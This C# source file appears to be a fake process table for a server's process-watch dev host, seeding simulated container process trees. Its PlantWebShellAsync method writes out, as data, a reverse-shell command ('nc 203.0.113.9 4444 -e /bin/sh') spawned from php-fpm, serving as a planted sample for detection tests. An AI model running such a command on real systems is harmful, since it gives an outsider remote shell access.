using System.Net;
using Runova.ServerCore.Contracts;
using Runova.ServerCore.Docker;
using Runova.ServerCore.ProcessWatch;

namespace Runova.ServerCore.DevHost.Fakes;

/// <summary>
/// The pretend server's process table for the process watch (T038): the host's own daemons, and
/// for every running container of the pretend engine a tree like its image would start (nginx and
/// its workers, node, postgres...), under a containerd-shim on the host. shop-api-1's HEALTHCHECK
/// is caught mid-run. Tests and /dev/processes/suspicious plant more; Kill takes a process away.
/// </summary>
internal sealed class FakeProcesses(InMemoryDockerEngine docker, TimeProvider time) : IProcReader, IProcessSignals
{
    /// <summary>The pretend core's own PID, under systemd.</summary>
    public const int CorePid = 700;

    private readonly Lock _gate = new();
    private readonly List<ProcEntry> _planted = [];
    private readonly HashSet<int> _killed = [];
    private readonly Dictionary<int, long> _cpu = [];
    private readonly long _bootMs = time.GetUtcNow().AddHours(-6).ToUnixTimeMilliseconds();

    /// <summary>Why the table cannot be read, as LinuxProcReader would say it; null reads normally.</summary>
    public string? Problem { get; set; }

    /// <summary>False drops the containers' processes, as a core in its own PID namespace sees it.</summary>
    public bool SeesContainers { get; set; } = true;

    /// <summary>Every kill asked for, in order: pid and start ticks.</summary>
    public List<(int Pid, long StartTicks)> Kills { get; } = [];

    public void Plant(ProcEntry process)
    {
        ArgumentNullException.ThrowIfNull(process);
        lock (_gate)
        {
            _planted.RemoveAll(p => p.Pid == process.Pid);
            _killed.Remove(process.Pid);
            _planted.Add(process);
        }
    }

    public void Remove(int pid)
    {
        lock (_gate)
        {
            _planted.RemoveAll(p => p.Pid == pid);
            _killed.Add(pid);
        }
    }

    /// <summary>Sets a process's CPU time so far, in ticks (USER_HZ).</summary>
    public void SetCpu(int pid, long ticks)
    {
        lock (_gate)
        {
            _cpu[pid] = ticks;
        }
    }

    /// <summary>The full id of a running container, by name.</summary>
    public async Task<string> IdOfAsync(string name, CancellationToken cancellationToken = default) =>
        (await docker.ListContainersAsync(cancellationToken)).Single(c => c.Summary.Name == name).Summary.Id;

    /// <summary>The PID the seeded tree gives the main process of a container, by name.</summary>
    public async Task<int> MainPidAsync(string name, CancellationToken cancellationToken = default)
    {
        var running = await RunningAsync(cancellationToken);
        return Base(running.FindIndex(c => c.Name == name)) + 1;
    }

    /// <summary>php-fpm starting a shell that runs nc to an outside address, in the named container (the DevHost's planted web shell).</summary>
    public async Task<IReadOnlyList<ProcEntry>> PlantWebShellAsync(string name, CancellationToken cancellationToken = default)
    {
        var running = await RunningAsync(cancellationToken);
        var index = running.FindIndex(c => c.Name == name);
        if (index < 0)
        {
            throw new InvalidOperationException($"{name} is not running.");
        }

        var id = running[index].Id;
        var pid = Base(index) + 50;
        var start = Ticks() - 200;
        ProcEntry[] planted =
        [
            Entry(pid, Base(index), "php-fpm8.2", ["php-fpm: master process (/usr/local/etc/php-fpm.conf)"], "/usr/local/sbin/php-fpm", id, 0, start - 5_000),
            Entry(pid + 1, pid, "php-fpm8.2", ["php-fpm: pool www"], "/usr/local/sbin/php-fpm", id, 33, start - 4_000),
            Entry(pid + 2, pid + 1, "sh", ["sh", "-c", "nc 203.0.113.9 4444 -e /bin/sh"], "/bin/dash", id, 33, start),
            Entry(pid + 3, pid + 2, "nc", ["nc", "203.0.113.9", "4444", "-e", "/bin/sh"], "/bin/nc.openbsd", id, 33, start + 1) with
            {
                Connections = [new ProcConnection(new IPEndPoint(IPAddress.Parse("172.20.0.3"), 48_812), new IPEndPoint(IPAddress.Parse("203.0.113.9"), 4444), true)],
            },
        ];
        foreach (var process in planted)
        {
            Plant(process);
        }

        return planted;
    }

    public async Task<ProcTable> ReadAsync(CancellationToken cancellationToken)
    {
        if (Problem is { } problem)
        {
            return ProcTable.Unavailable(problem);
        }

        var running = SeesContainers ? await RunningAsync(cancellationToken) : [];
        var processes = new List<ProcEntry>
        {
            Entry(1, 0, "systemd", ["/sbin/init"], "/usr/lib/systemd/systemd", null, 0, 10),
            Entry(410, 1, "sshd", ["sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups"], "/usr/sbin/sshd", null, 0, 400),
            Entry(500, 1, "dockerd", ["/usr/bin/dockerd", "-H", "fd://", "--containerd=/run/containerd/containerd.sock"], "/usr/bin/dockerd", null, 0, 500),
            Entry(CorePid, 1, "Runova.ServerCo", ["/opt/runova/core/Runova.ServerCore"], "/opt/runova/core/Runova.ServerCore", null, 0, 700),
        };
        for (var index = 0; index < running.Count; index++)
        {
            processes.AddRange(TreeOf(running[index], Base(index)));
        }

        lock (_gate)
        {
            processes.RemoveAll(p => _killed.Contains(p.Pid));
            processes.AddRange(_planted.Where(p => SeesContainers || p.ContainerId is null));
            return new ProcTable([.. processes.Select(p => _cpu.TryGetValue(p.Pid, out var ticks) ? p with { CpuTicks = ticks } : p)], _bootMs);
        }
    }

    public (KillOutcome Outcome, string? Error) Kill(int pid, long startTicks)
    {
        var table = ReadAsync(CancellationToken.None).GetAwaiter().GetResult();
        lock (_gate)
        {
            Kills.Add((pid, startTicks));
            if (!table.Processes.Any(p => p.Pid == pid && p.StartTicks == startTicks))
            {
                return (KillOutcome.Gone, null);
            }

            _planted.RemoveAll(p => p.Pid == pid);
            _killed.Add(pid);
            return (KillOutcome.Killed, null);
        }
    }

    private static int Base(int index) => 10_000 + (index * 1_000);

    private long Ticks() => (time.GetUtcNow().ToUnixTimeMilliseconds() - _bootMs) / 10;

    private static ProcEntry Entry(int pid, int parent, string comm, string[] argv, string exe, string? container, int uid, long start) =>
        new(pid, parent, comm, argv, exe, false, uid, uid switch { 0 => "root", 33 => "www-data", 101 => "nginx", 999 => "postgres", _ => "app" }, start, 0, container, [], false);

    private async Task<List<Running>> RunningAsync(CancellationToken cancellationToken)
    {
        var running = new List<Running>();
        foreach (var container in (await docker.ListContainersAsync(cancellationToken)).Where(c => c.Summary.State == ContainerState.Running).OrderBy(c => c.Summary.Name, StringComparer.Ordinal))
        {
            var inspected = await docker.InspectContainerAsync(container.Summary.Id, cancellationToken);
            running.Add(new Running(container.Summary.Id, container.Summary.Name, container.Summary.Image, inspected.Details.Command, inspected.Healthcheck));
        }

        return running;
    }

    /// <summary>The processes an image like this one starts, under a shim at <paramref name="shim"/>.</summary>
    private IEnumerable<ProcEntry> TreeOf(Running container, int shim)
    {
        var id = container.Id;
        var main = shim + 1;
        var start = 1_000 + (shim / 10);
        yield return Entry(shim, 1, "containerd-shim", ["/usr/bin/containerd-shim-runc-v2", "-namespace", "moby", "-id", id], "/usr/bin/containerd-shim-runc-v2", null, 0, start - 1);
        if (container.Image.StartsWith("nginx", StringComparison.Ordinal))
        {
            yield return Entry(main, shim, "nginx", ["nginx: master process nginx -g daemon off;"], "/usr/sbin/nginx", id, 0, start);
            yield return Entry(main + 1, main, "nginx", ["nginx: worker process"], "/usr/sbin/nginx", id, 101, start + 1);
            yield return Entry(main + 2, main, "nginx", ["nginx: worker process"], "/usr/sbin/nginx", id, 101, start + 1);
        }
        else if (container.Image.StartsWith("postgres", StringComparison.Ordinal))
        {
            yield return Entry(main, shim, "postgres", ["postgres"], "/usr/lib/postgresql/17/bin/postgres", id, 999, start);
            yield return Entry(main + 1, main, "postgres", ["postgres: checkpointer "], "/usr/lib/postgresql/17/bin/postgres", id, 999, start + 1);
            yield return Entry(main + 2, main, "postgres", ["postgres: walwriter "], "/usr/lib/postgresql/17/bin/postgres", id, 999, start + 1);
        }
        else if (container.Command is ["node", ..])
        {
            yield return Entry(main, shim, "node", [.. container.Command], "/usr/local/bin/node", id, 1000, start);
            // A node app starting git: normal, and stays quiet.
            yield return Entry(main + 1, main, "git", ["git", "fetch", "--quiet", "origin"], "/usr/bin/git", id, 1000, start + 3_000);
        }
        else
        {
            var argv = container.Command.Count > 0 ? container.Command : ["/bin/app"];
            var name = argv[0][(argv[0].LastIndexOf('/') + 1)..];
            yield return Entry(main, shim, name.Length > 15 ? name[..15] : name, [.. argv], argv[0].StartsWith('/') ? argv[0] : "/usr/bin/" + name, id, 0, start);
        }

        // The image's HEALTHCHECK, caught while Docker runs it: quiet by design.
        if (container.Healthcheck is ["CMD-SHELL", var text])
        {
            yield return Entry(main + 10, shim, "sh", ["/bin/sh", "-c", text], "/bin/dash", id, 1000, Ticks());
            yield return Entry(main + 11, main + 10, "curl", ["curl", "-fs", "http://localhost:3000/health"], "/usr/bin/curl", id, 1000, Ticks());
        }
    }

    private sealed record Running(string Id, string Name, string Image, IReadOnlyList<string> Command, IReadOnlyList<string>? Healthcheck);
}
